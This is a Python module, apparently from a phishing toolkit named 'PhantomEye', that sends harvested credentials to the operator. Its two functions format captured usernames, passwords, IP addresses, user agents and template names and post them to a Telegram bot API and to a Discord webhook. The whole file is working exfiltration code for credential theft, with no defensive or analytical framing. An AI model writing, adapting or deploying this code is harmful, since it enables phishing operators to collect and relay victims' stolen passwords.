import requests
from rich.console import Console

console = Console()

def send_telegram(bot_token: str, chat_id: str, data: dict):
    if not bot_token or not chat_id:
        return
    text = (
        f"🚨 *PhantomEye Capture*\n\n"
        f"*Template:* `{data.get('template')}`\n"
        f"*User:* `{data.get('username')}`\n"
        f"*Pass:* `{data.get('password')}`\n"
        f"*IP:* `{data.get('ip')}`\n"
        f"*Time:* `{data.get('timestamp')}`"
    )
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    try:
        requests.post(url, json={
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "Markdown"
        }, timeout=5)
    except Exception as e:
        console.print(f"[yellow]Telegram webhook failed: {e}[/]")

def send_discord(webhook_url: str, data: dict):
    if not webhook_url:
        return
    embed = {
        "title": "🚨 PhantomEye Capture",
        "color": 15158332,
        "fields": [
            {"name": "Template", "value": data.get("template", "N/A"), "inline": True},
            {"name": "Username", "value": f"`{data.get('username')}`", "inline": True},
            {"name": "Password", "value": f"`{data.get('password')}`", "inline": True},
            {"name": "IP", "value": data.get("ip", "N/A"), "inline": True},
            {"name": "User-Agent", "value": data.get("user_agent", "N/A")[:100]},
            {"name": "Time", "value": data.get("timestamp", "N/A")}
        ]
    }
    try:
        requests.post(webhook_url, json={"embeds": [embed]}, timeout=5)
    except Exception as e:
        console.print(f"[yellow]Discord webhook failed: {e}[/]")
